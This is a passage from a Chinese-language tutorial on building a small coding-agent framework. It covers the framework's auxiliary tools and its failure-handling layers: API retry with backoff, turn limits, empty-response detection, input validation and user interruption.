| **实现** | `urllib.request` + HTML → Markdown 转换 | DuckDuckGo 即时回答 API |

> WebFetch 结果被缓存 15 分钟。跨 host 的重定向会返回给 LLM 而不是自动跟随。

---

#### AskUserQuestion — 交互式提问

[tools/ask_tool.py](tools/ask_tool.py)

**功能：** 当 LLM 遇到需要用户决策的问题时，用这个工具向用户展示多选题。

```python
class AskUserQuestionTool(Tool):
    def input_schema(self):
        return {
            "properties": {
                "questions": {
                    "type": "array",
                    "items": {
                        "properties": {
                            "question": {"type": "string"},
                            "header": {"type": "string"},   # 12 字符内的标签
                            "options": {"type": "array", "minItems": 2, "maxItems": 4},
                            "multiSelect": {"type": "boolean"},
                        }
                    }
                }
            }
        }
```

> 每个问题最多 4 个选项。支持单选和多选。用户始终可以选择 "Other" 输入自定义回复。

---

#### EnterPlanMode / ExitPlanMode — 计划模式

[tools/plan_tools.py](tools/plan_tools.py)

**功能：** LLM 进入计划模式后，Permission System 拒绝所有非只读工具（只允许 Read/Glob/Grep/WebFetch 等）。LLM 只能读代码、写计划，不能改代码。用户批准计划后，ExitPlanMode 退出计划模式，工具限制解除。

**与 VerifyPlanExecution 的配合：** 计划执行完毕后，LLM 调 VerifyPlanExecution 对比计划文件和 git diff，验证所有计划中的文件变更都已完成。

---

#### NotebookEdit — Jupyter 笔记本编辑

[tools/notebook_tool.py](tools/notebook_tool.py)

**功能：** 编辑 Jupyter .ipynb 文件的单个 cell（替换/插入/删除）。支持 `code` 和 `markdown` 两种 cell 类型。

---

#### Brief — 会话摘要上传

[tools/brief_tool.py](tools/brief_tool.py)

**功能：** 上传对话上下文生成摘要/简报。简约实现——接收内容字符串，返回格式化的 Markdown 摘要。

---

#### TerminalCapture — 终端历史回放

[tools/terminal_capture.py](tools/terminal_capture.py)

**功能：** 回顾最近执行的 shell 命令的输出，不需要重新执行命令。

- `count` 参数：显示最近 N 条（默认 5，最大 20）
- `filter` 参数：按命令关键词过滤
- `format` 参数：`summary`（命令 + 退出码 + 前 200 字符）/ `full`（完整输出）

**历史注入：** BashTool 和 PowerShellTool 执行命令后自动调用 `record_command(command, cwd, exit_code, stdout, stderr)` 写入全局 `_command_history` 列表。

---

#### VerifyPlanExecution — 计划验证

[tools/verify_plan.py](tools/verify_plan.py)

**功能：** 对比 plan 文件（`.claude/plans/*.md`）中的预期文件变更与 `git diff` 的实际变更，生成验证报告。

```python
async def call(self, input_data, context):
    # 1. 找到最新 plan 文件
    plan_file = _find_latest_plan(working_dir)
    # 2. 解析 plan 中的预期文件列表（正则提取 markdown 链接 + file:line 引用）
    expected_files = _parse_plan_files(plan_content)
    # 3. 获取 git diff --stat 的实际变更文件
    diff_info = await _get_git_diff(working_dir)
    # 4. 逐文件对比 → 生成报告（completed / incomplete / unexpected）
```

> `strict` 模式：计划外的文件变更也标记为失败。非 strict 模式：额外的变更只是列出，不算失败。

---

#### ToolSearch — 延迟工具发现

[tools/tool_search.py](tools/tool_search.py) — 详见第 13 章 MCP 协议。支持 `select:<name>` 直接选择和关键词搜索两种模式，CamelCase 拆分 + MCP 前缀解析 + 多维度评分。


---

### 16. Failure Handling — Agent 崩不掉的五道闸 ⭐⭐⭐⭐⭐

**第 16 步：`retry.py` 挡住 API 抖动 → `loop.py` 轮次上限挡住死循环 → 空响应检测挡住静默退出 → `_validate_tool_input()` 挡住非法参数 → `request_abort()` 让用户随时喊停**

所属文件：`agent/retry.py` — `should_retry()` / `get_retry_delay()` / `with_retry()`
        `agent/loop.py` — `_call_llm()` / `_run_loop()` 的三处闸门 / `_validate_tool_input()` / `request_abort()`
        `main.py` — Ctrl+C → `loop.request_abort()`
        `test_resilience.py` — 六组回归测试

#### 一句话定义

**Agent 是长跑选手，不是短跑选手。** 一次任务要跑几十轮 LLM 调用、上百次工具执行，任何一环抛出未捕获异常，前面所有进度就白费了。失败处理的目标不是"永不出错"，而是**让每一类错误都有一个明确的、不中断整个会话的去处**。

---

#### 失败处理的两个方向：回填 vs 兜住

先建立一个直觉，后面所有设计都从这里推出来：

```
                       ┌─ 模型能自己修的错 ──→ 回填给模型（is_error=True）
   出错了              │     文件不存在、参数写错、命令返回非零、权限被拒
      │                │     → 模型看到错误消息，下一轮换个写法重试
      ├────────────────┤
                       │
                       └─ 模型修不了的错 ────→ 框架自己兜住（不抛给上层）
                             网络断了、限流了、模型返回空、循环停不下来
                             → 重试 / 降级 / 停止，用户看到明确提示
```

**回填**这条路 mini-agent 一直做得不错——工具层的异常全部转成 `ToolResult(is_error=True)` 送回模型。真正的缺口在**兜住**这条路：以前 `_call_llm()` 是裸调用，一次网络抖动就把整个会话炸掉。

---

#### 第 1 步：`retry.py` — API 抖动不该炸掉会话

[agent/retry.py:35-77](agent/retry.py#L35-L77) —— 先分类，再决定要不要重试：

```python
def should_retry(err):
    if isinstance(err, (APIConnectionError, APITimeoutError)):
        return True                 # 网络抖动、keep-alive socket 失效
    status = getattr(err, "status_code", None)
    if status == 429:  return True  # 限流，服务端会给 retry-after
    if status in (408, 409): return True
    return status >= 500            # 5xx 服务端错误，含 529 过载
    # 400/401/403/404 → False：重试 10 次也不会变好
```

> 这个分类是重点。**不可重试的错误必须立刻抛出**——对一个 400 参数错误退避 10 次，只是把一个 1 秒的失败拖成 60 秒的失败。

[agent/retry.py:79-92](agent/retry.py#L79-L92) —— 退避时间怎么算：

```python
def get_retry_delay(attempt, err):
    retry_after = _get_retry_after(err)      # 1. 服务端说等多久，就等多久
    if retry_after is not None:
        return retry_after

    delay = min(0.5 * (2 ** (attempt - 1)), 32.0)   # 2. 指数退避 0.5→1→2→4...→32s
    return delay * (1 + random.random() * 0.25)     # 3. 叠加 25% 随机抖动
```

三层，每层都有存在理由：

| 层 | 作用 | 不做会怎样 |
|---|---|---|
| 服从 `retry-after` | 服务端最清楚什么时候恢复 | 你猜的时间比它给的更差 |
| 指数退避 | 服务端过载时给它喘息 | 定间隔重试等于持续加压 |
| 随机 jitter | 打散重试时刻 | 多个 agent 同时被限流 → 同时重试 → 再次同时被限流 |

第三条最容易被忽略：**没有 jitter，N 个 agent 会像节拍器一样步调一致地砸同一个尖峰**。

[agent/retry.py:94-118](agent/retry.py#L94-L118) —— 包装器本体只有十几行：

```python
async def with_retry(fn, max_retries=10, on_retry=None):
    attempt = 0
    while True:
        try:
            return await fn()            # fn 是无参 async 工厂，每次重新调用
        except Exception as err:
            attempt += 1
            if attempt > max_retries or not should_retry(err):
                raise                    # 抛出去，交给上层决定降级还是报错
            await asyncio.sleep(get_retry_delay(attempt, err))
```

---

#### 第 2 步：`_call_llm()` 接上重试，调用处再兜一层

[agent/loop.py:657-687](agent/loop.py#L657-L687)：

```python
async def _call_llm(self, system_prompt, messages, tools):
    def _note(attempt, delay, err):
        print(f"\n[API {type(err).__name__}] {err} —— 第 {attempt}/10 次重试，{delay:.1f}s 后")

    return await with_retry(
        lambda: self.client.messages.create(...),   # ← 传工厂，不是传 coroutine
        on_retry=_note,
    )
```

> 注意传的是 `lambda`。Python 的 coroutine 对象只能 await 一次，直接传 `client.messages.create(...)` 的结果，第二次重试会报 `cannot reuse already awaited coroutine`。

[agent/loop.py:307-318](agent/loop.py#L307-L318) —— 重试耗尽之后还有一层：

```python
try:
    response = await self._call_llm(...)
except Exception as e:
    # 重试已耗尽，或错误本身不可重试（400/401/404）。
    # 关键：不让异常穿透 _run_loop —— 否则整个会话崩掉，
    # 而此刻 transcript 里的进度是完整的，用户应该能 /resume。
    yield f"\n[API call failed: {type(e).__name__}: {e}]\n"
    return
```

**为什么"崩溃"和"优雅退出"差别这么大？** 因为第 8 章的 transcript 是每轮追加落盘的。优雅退出时会话记录完整，用户 `/resume` 就能接着跑；异常穿透则整个 Python 进程栈被打断，用户只看到一堆 traceback。同样是失败，一个能续，一个不能。

---

#### 第 3 步：轮次上限 —— 死循环的最后一道闸

[agent/loop.py:211-217](agent/loop.py#L211-L217)：

```python
if turn > self.config.max_turns:            # 默认 50，可用 MAX_TURNS 环境变量覆盖
    yield f"\n[Max turns reached ({self.config.max_turns}), stopping]\n"
    return
```

模型陷进"读文件 → 编辑 → 读同一个文件 → 又编辑"的循环时，它自己是不会停的——每一轮在它看来都是合理的下一步。没有这道闸，唯一的止损手段是用户看着 token 烧完然后 Ctrl+C。

**autonomous 模式的特殊处理**：常驻 agent 一辈子只能跑 50 轮显然不对。所以计数在认领新任务或收到新消息时重置（[agent/loop.py:387](agent/loop.py#L387)、[agent/loop.py:403](agent/loop.py#L403)）：

```python
if available:
    idle_cycles = 0
    state.turn_count = 1        # 新任务 → 重置轮次预算
```

语义因此变成"**每个任务最多 50 轮**"，而不是"这个进程最多 50 轮"。

> 参考原型 cc-haha 在 maxTurns 之外还有三道：花费上限 `maxBudgetUsd`、token 收益递减检测（连续 3 轮 token 增量 < 500 判定原地打转）、autocompact 连续失败 3 次熔断。有意思的是**它同样没有"连续调用同一工具"的显式循环检测**——靠这四道防线兜住。

---

#### 第 4 步：空响应 —— 沉默不等于完成

这是最隐蔽的一个 bug。原来的判断是：

```python
if not tool_uses:
    return        # 没有工具调用 → 任务完成
```

但"没有工具调用"有两种完全不同的情况：

| 情况 | `text_content` | 含义 |
|---|---|---|
| 模型说"改好了" | 有内容 | ✅ 真的完成了 |
| 模型返回空 content / 只有 thinking 块 | 空 | ❌ 出问题了，但被当成完成 |

第二种情况下用户看到的是 **agent 一声不吭就结束了**，还以为任务做完了。

[agent/loop.py:332-352](agent/loop.py#L332-L352) 的修法：

```python
if not tool_uses and not text_content.strip():
    state.empty_response_count += 1
    if state.empty_response_count >= MAX_EMPTY_RESPONSES:      # 3 次
        yield f"\n[Error: model returned {MAX_EMPTY_RESPONSES} empty responses, stopping]\n"
        return
    yield f"\n[Empty response, retrying ({state.empty_response_count}/3)]\n"
    # 注意不把空 assistant 消息写进上下文 —— 空 content 会让下一次 API 调用直接 400
    context.messages.append({
        "role": "user",
        "content": "[System] Your last response was empty. Continue with the task, "
                   "or state explicitly that it is complete.",
    })
    continue

state.empty_response_count = 0    # 正常响应 → 清零，只惩罚"连续"空响应
```

两个容易踩的坑：

1. **不能把空的 assistant 消息追加进上下文**。Anthropic API 要求每条消息 content 非空，塞进去下一轮直接 400——错误处理代码自己制造了新错误。
2. **必须是"连续"计数**。正常响应后清零，否则一次长会话里零散出现的 3 次空响应会误杀。

---

#### 第 5 步：参数校验 —— 让模型看懂自己错在哪

模型漏传必填参数时，以前的路径是：

```
tool_use.input = {}  →  BashTool 里 input_data["command"]  →  KeyError: 'command'
                     →  最外层 except  →  "Tool execution error: 'command'"
                     →  模型：???  →  原样重试同一个非法调用
```

`Tool` 基类一直有 `validate_input()`（[tools/base.py:113](tools/base.py#L113)），`input_schema()` 里也声明了 `required`，但 `_execute_tool()` **从来没调用过它们**——校验链是断的。

[agent/loop.py:769-800](agent/loop.py#L769-L800) 把它接上：

```python
async def _validate_tool_input(self, tool, input_data, context):
    schema = tool.input_schema() or {}

    # 1. required 字段检查（源码用 zod safeParse 做完整类型校验，这里只做必填）
    missing = [f for f in schema.get("required", []) if f not in input_data]
    if missing:
        return (f"missing required parameter(s): {', '.join(missing)}. "
                f"{tool.name} accepts: {', '.join(schema.get('properties', {}).keys())}")

    # 2. 工具自定义校验（SkillTool 的是 async，两种都支持）
    error = tool.validate_input(input_data, context)
    if inspect.isawaitable(error):
        error = await error
    return error
```

现在模型收到的是：

```
InputValidationError: missing required parameter(s): text. Echo accepts: text
```

**错误消息里带上可用参数列表**，模型下一轮就能改对。这是"回填给模型"这条路的精髓——错误消息是写给模型看的 prompt，不是写给日志看的。

> 校验放在 PreToolUse hook **之前**：参数都不合法，没必要惊动 hook 和权限系统。

---

#### 第 6 步：中断 —— 让 abort_signal 真的能被 set

`abort_signal` 之前是个摆设：[agent/loop.py](agent/loop.py) 里创建了、检查了，但**运行路径上没有任何地方 `set()` 它**。

修法分两半。loop 侧把信号从"每次 run 新建"改成"实例持有"，外部才拿得到句柄（[agent/loop.py:168-175](agent/loop.py#L168-L175)）：

```python
def request_abort(self):
    """对应 QueryEngine.interrupt() → abortController.abort()"""
    self._abort_signal.set()
```

main 侧在 agent 运行期间临时接管 SIGINT（[main.py:356-363](main.py#L356-L363)）：

```python
prev_sigint = signal.signal(signal.SIGINT, lambda _s, _f: loop.request_abort())
try:
    async for chunk in loop.run(user_input):
        print(chunk, end="", flush=True)
finally:
    signal.signal(signal.SIGINT, prev_sigint)   # 回到提示符恢复原行为
```

三个设计点：

- **只在运行期间替换**。回到 `> ` 输入提示符后恢复默认行为，Ctrl+C 依然是退出程序。
- **处理器不抛异常**，只置位。这样循环是在轮次边界处**优雅退出**（transcript 完整、可 resume），而不是在随机位置被 KeyboardInterrupt 撕开。
- **检查点放在轮次最顶端**（[agent/loop.py:205-209](agent/loop.py#L205-L209)）。放在 compact 之后的话，Ctrl+C 之后还会先跑一次 compact——那也是一次 API 调用，用户会觉得"我按了怎么没反应"。

已知限制：**中断在轮次边界生效**，正在执行的 API 调用或 Bash 命令不会被强杀。按下去到真正停止，最长要等当前这一步跑完。

---

#### 完整防御链

```
用户输入
   ↓
┌──────────────── 每轮循环顶部 ────────────────┐
│  ① abort_signal.is_set()  → [Aborted] 退出   │  ← Ctrl+C
│  ② turn > max_turns       → 停止             │  ← 死循环
└──────────────────────────────────────────────┘
   ↓
_call_llm()
   ├─ 网络/429/5xx  → with_retry 退避重试（最多 10 次，服从 retry-after）
   ├─ 400/401/404   → 立刻抛出，不浪费退避
   └─ 重试耗尽      → ③ 调用处 except → [API call failed] 优雅退出（可 /resume）
   ↓
解析响应
   └─ ④ 空响应 → 注入 nudge 重试，连续 3 次 → 报错退出
   ↓
_execute_tool()
   ├─ 未知工具名        → is_error 回填
   ├─ ⑤ 参数校验失败    → InputValidationError 回填（带可用参数列表）
   ├─ hook / 权限拒绝   → is_error 回填
   └─ 工具内部抛异常    → is_error 回填
   ↓
回到循环顶部
```

**每一条路径的终点都不是 traceback**——要么回填给模型让它自己修，要么优雅退出让用户能 resume。

---

#### 和参考原型 cc-haha 的差距

补上五道闸之后，还剩下这些原型有、mini-agent 没有的兜底。按值得补的优先级排：

| 兜底 | 原型做法 | mini-agent 现状 |
|---|---|---|
| **子 Agent 超时** | 无限阻塞是真实故障源 | ❌ [tools/agent_tool.py](tools/agent_tool.py) 没有 `asyncio.wait_for` |
| **子 Agent 崩溃返回部分结果** | 有 partial assistant 消息就返回，让父 agent 看到进展 | ❌ 一律返回 `Sub-agent failed`，前面的活全丢 |
| **空 tool_result 注入占位标记** | 空输出注入 `(Tool completed with no output)`，防止模型触发 `\n\nHuman:` 终止序列 | ❌ 空就是空 |
| **529 过载 → 切备用模型** | 连续 3 次 529 抛 `FallbackTriggeredError`，换模型继续 | ❌ 只有重试，没有降级模型 |
| **max_tokens 动态下调** | 解析"input + max_tokens 超限"错误，自动降 max_tokens 重试 | ❌ `max_tokens=8000` 硬编码 |
| **transcript 进循环前先写** | 否则"发完立刻杀进程"会导致 resume 找不到会话 | ⚠️ 每轮 assistant 后写，第一轮崩溃无救 |
| **并发工具失败隔离** | 只有 Bash 失败才级联取消兄弟工具，Read/WebFetch 失败不连坐 | ⚠️ `gather` 没传 `return_exceptions=True`，靠内层全捕获掩盖 |
| **Redis 断线自动重连** | — | ⚠️ 连接失败后整个进程不再重试 |
| **花费上限 / token 收益递减检测** | `maxBudgetUsd` + 连续 3 轮增量 < 500 判定原地打转 | ❌ 只有轮次上限 |

反过来也有原型没做、而我们必须自己做的：**Windows GBK 编码兜底**。原型 `utils/Shell.ts` 一律按 utf8 解码子进程输出，全仓库找不到 GBK/cp936 处理——中文 Windows 下子进程输出 GBK 字节流会直接乱码。这条只能自己补，抄不到。

---

#### 怎么验证这些闸真的在工作

[test_resilience.py](test_resilience.py) 六组测试，全部用假 LLM 客户端，不联网不烧 token：

```bash
python test_resilience.py
```

```
1. API 重试退避      —— 错误分类 / 指数退避上界 / retry-after / 529 重试后成功 / 400 立刻抛
2. API 失败被兜住    —— 不可重试错误 → 优雅退出，不抛异常
3. max_turns         —— 5 轮上限下恰好调用 5 次 API 就停
4. 空响应            —— 重试 3 次后报错；只有 thinking 块也算空；有文本不误报
5. 参数校验          —— 漏参 → InputValidationError；自定义 validate_input 被调用
6. 中断              —— request_abort() 后不再调 API；下次 run 自动 clear
```

关键测试手法：**断言 API 调用次数**。`max_turns=5` 就该恰好调 5 次，空响应就该恰好调 3 次——这类"闸门"类的机制，只测最终输出容易漏掉"多跑了几轮才停"的 bug。



